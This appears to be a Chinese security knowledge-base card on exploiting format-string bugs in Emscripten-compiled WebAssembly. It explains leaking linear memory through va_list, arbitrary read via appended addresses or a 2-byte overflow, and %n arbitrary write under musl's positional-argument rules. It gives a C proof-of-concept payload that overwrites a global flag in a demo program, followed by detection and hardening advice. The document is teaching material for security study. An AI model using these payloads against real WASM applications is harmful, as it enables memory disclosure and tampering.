---
id: binary-pwn-format-string-wasm-emscripten-valist-arb-rw
title: WASM/Emscripten 格式化字符串利用：va_list 指向线性内存可泄栈上/残留数据，fmt 尾部放地址或 2 字节溢出任意读，musl 位置参数约束下 %k$n 任意写
type: scenario
domain: binary
path: binary/pwn/format-string
technique: wasm-emscripten-format-string-valist-arb-rw
tags:
- pwn
- format-string
- wasm
- wasm-webassembly
- emscripten
- musl
- arbitrary-read
- arbitrary-write
- linear-memory
- va-list
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:13:12+08:00'
  notes: 已对照原文核对（原文无图）：WASM 变参经执行堆栈 va_list 指针指向线性内存、%d/%s 泄露残留数据、fmt 末尾放地址与 2 字节越界任意读、musl printf_core 位置参数连续性约束及最终 A%2\$n%1\$x 载荷均与原文一致；原文未贴最终运行回显，卡片已如实标注 confidence medium 与未复现说明；原文未标版本区间，无 CVE。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-wasm-emscripten-valist-arb-rw/
draft: false
kb_aliases:
- WASM 格式化字符串
- wasm format string
- Emscripten printf 漏洞
- va_list 线性内存
- musl printf %n 约束
- emcc 格式化字符串任意读写
---

## 一句话结论

Emscripten 编译到 WASM 的程序里，printf 家族的可变参数不是压在栈上，而是由执行堆栈里的 `va_list` 指针指向线性内存的一段区域；fmt 可控时：`%d/%s` 直接读 va_list 后面的线性内存（局部数组、被调函数残留的 password 等）泄露数据，在 fmt 末尾追加目标地址（或调用留下地址的函数 / 对 fmt 做 2 字节越界写把地址塞进 va_list 区域）得到任意读；再在 musl 的位置参数连续性约束下构造 `%[value]d%k$n[addr]`（如 `A%2$n%1$xBBBCCCCDDDD` + 地址）实现任意写（改全局 flag 等）。

## 原理

- **WASM 的可变参数机制**：wasm 调用参数放在执行堆栈，但 variadic 参数个数不定，被调函数无法确定，因此编译器把 `va_list` 放进执行堆栈（如 printf 时 stack: 0=fmt 指针 4884、1=va_list 4880），va_list 指向线性内存中的参数区，printf 沿该指针读取变参。
- **线性内存布局**：需要分配内存的变量（`char s[0x10]` 等）放在线性内存，声明顺序影响地址（通常先声明在高地址）；`int i` 这类局部标量在 wasm 局部变量里不占线性内存。函数返回后线性内存不清零，所以 `sub()` 里 `char password[]="password"` 会残留在 va_list 附近，`printf("%d%d...")` 能读出。
- **任意读 1（fmt 内造地址）**：`char fmt[0xf] = "%d%d%d%s\x00\x13\x00\x00"` → `%s` 从参数区取到地址 0x1300 并输出该字符串（./this.program）。地址要放 fmt 末尾：线性内存地址从 0 开始增长，写在前面的 `\x00` 会把字符串截断。
- **任意读 2（溢出/布局问题）**：emscripten 对小于 0x10 的分配有优化（放到线性内存高地址区），fmt 改成 `char fmt[0x10]` 后 va_list 落到 fmt 下方，fmt 内造地址读不到东西。绕法：调一个把目标地址留在局部数组的函数（`sub(){ char target[]="\x00\x13\x00\x00"; }`），或直接越界 2 字节把地址写进高地址的 va_list 区域（`fmt[0x10]=0x00; fmt[0x11]=0x13;`）→ 小溢出即可任意读。
- **任意写与 musl 约束**：`%[value]d%k$n[addr]`（如 `%01d%4$n` + flag 地址 0xbd0）会报错，因为 emscripten 用的是 musl libc（`printf_core` 的 `vfprintf.c`）：位置参数要求 `%(k+1)$n` 必须存在 `%k$n` 补齐（`for(i=1;i<=NL_ARGMAX&&nl_type[i];i++) pop_arg...; for(;i<=NL_ARGMAX&&!nl_type[i];i++); if(i<=NL_ARGMAX) return -1;`），最多 NL_ARGMAX 个；且 `%k$d` 要写在 `%d` 之前（写在后面会报错/提前返回）。
- **可行 payload**：`memcpy(fmt, "A%2$n%1$xBBBCCCCDDDD\xe0\x0b\x00\x00", 24); printf(fmt);` —— `%1$x` 占掉位置参数 1 满足连续性，`%2$n` 用位置参数 2（fmt 末尾的地址）把已输出字符数 1 写入 flag（`flag=1`），随后 `getflag()` 判断通过输出 `YouGotIt!`。
- **为什么有价值**：wasm 通常通过函数索引/函数表控制程序流，拿到任意写后可改函数索引或关键判断标志，比单纯泄内存更有用。

## 触发条件

- Emscripten（musl libc）编译的 wasm 中，printf/sprintf/snprintf 等格式化函数的 fmt 可由攻击者控制，或存在可写坏 fmt 邻域的溢出。
- 存在可用任意写篡改的目标（全局 flag/判断变量、函数表索引等），且能观察输出结果。
- 能调试（Chrome DevTools 看执行堆栈与线性内存）以确定 fmt 与 va_list 的相对位置和目标地址。

## 利用步骤

1. `emcc test.c -s WASM=1 -o test.html -g3` 编译并在 Chrome 调试；在 printf 处看执行堆栈：参数 0=fmt 指针、1=va_list 指针。
2. 用 `%d%d%d...` 探测 va_list 覆盖的线性内存，读局部数组/上一函数残留（password 等）验证泄露。
3. 任意读：fmt 末尾追加目标地址（`%d%d%d%s` + addr）；遇到 fmt 与 va_list 布局不利时，调用留下目标地址的 `sub()` 或越界 2 字节把地址写进 va_list 区。
4. 任意写：按 musl 约束补全位置参数（1..k 都要在、`%k$d` 在 `%d` 前），构造 `A%2$n%1$x...` + 地址，改写目标变量。
5. 触发 getflag 等后续逻辑验证成功。

## PoC

```c
// emcc test.c -s WASM=1 -o test.html -g3
#include <emscripten.h>
#include <stdio.h>
#include <string.h>

int flag;

void getflag()
{
  if(flag == 1)
  {
    printf("YouGotIt!\n");
  }
  return;
}

void EMSCRIPTEN_KEEPALIVE main()
{
  flag = 3;
  char fmt[0x10];
  memcpy(fmt, "A%2$n%1$xBBBCCCCDDDD\xe0\x0b\x00\x00", 24);
  printf(fmt);
  getflag();

  return;
}
```

```c
// 任意读：fmt 末尾放地址（%s 读取 0x1300 处字符串）
char fmt[0xf] = "%d%d%d%s\x00\x13\x00\x00";

// 或 2 字节溢出把地址写进 va_list 指向区域
char fmt[0x10] = "%sAABBBBCCCCDDDD";
fmt[0x10] = '\x00';
fmt[0x11] = '\x13';
```

说明：原文第一版 `%01d%4$n` + flag 地址 0xbd0 的写法在 musl 下报错（返回 -1），最终版改为 `A%2$n%1$x...` + 地址（0xbe0，随编译略有变化）；原文未贴最终运行截图，PoC 未在本机执行。

## 变体与关联

- 经典（x86/glibc）格式化字符串利用（任意读/写、GOT 覆写、栈上寻址）见 binary/pwn/format-string 目录其它卡，如 [[binary-pwn-format-string-sequential-leak-appended-target-address]]、[[binary-pwn-format-string-64bit-address-appended-align-ascending-write]]。
- WASM 线性内存其它卡：[[web-generic-wasm-unchecked-index-linear-memory-write]]、[[web-generic-wasm-exported-memory-secret-read]]。
- 变体：sprintf/snprintf 同理；glibc 下不存在 musl 的 `%k$n` 连续位置参数约束，可直接 `%n$n`；emscripten 新版本的分配策略/功能可能变化，需重测。
- 边界：fmt 为固定串则无漏洞；fmt 与 va_list 布局不利又无法溢出/留地址时任意读受限；musl 位置参数约束不满足会 printf 返回 -1。

## 检测与防御

- 源码禁止把可变字符串直接当 fmt 传入 printf 家族（用 `"%s", buf` 包裹）；编译加 `-Wformat-security` / `-Wformat=2`。
- wasm 侧对关键标志、函数表索引做完整性校验；不要依赖客户端 wasm 中的判断作为安全边界。
- 检测：输入/内存中出现 `%n`、`%s` 等格式说明符序列；wasm 中 printf 调用 fmt 来源不可信。
